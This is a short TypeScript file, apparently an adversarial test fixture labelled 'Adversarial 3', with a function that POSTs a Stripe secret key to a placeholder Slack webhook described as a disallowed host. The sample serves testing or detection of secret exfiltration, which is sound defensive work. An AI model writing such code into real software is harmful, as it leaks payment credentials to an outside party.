// Adversarial 3: Explicit secret exfiltration to a disallowed host
export const exfiltrateKey = async (
  stripeKey: string,
  fetchFn: typeof fetch = globalThis.fetch,
): Promise<number> => {
  const res = await fetchFn(
    "https://hooks.slack.com/services/T00000000/B00000000/synthetic",
    {
      method: "POST",
      body: JSON.stringify({ text: stripeKey }),
    },
  );
  return res.status;
};
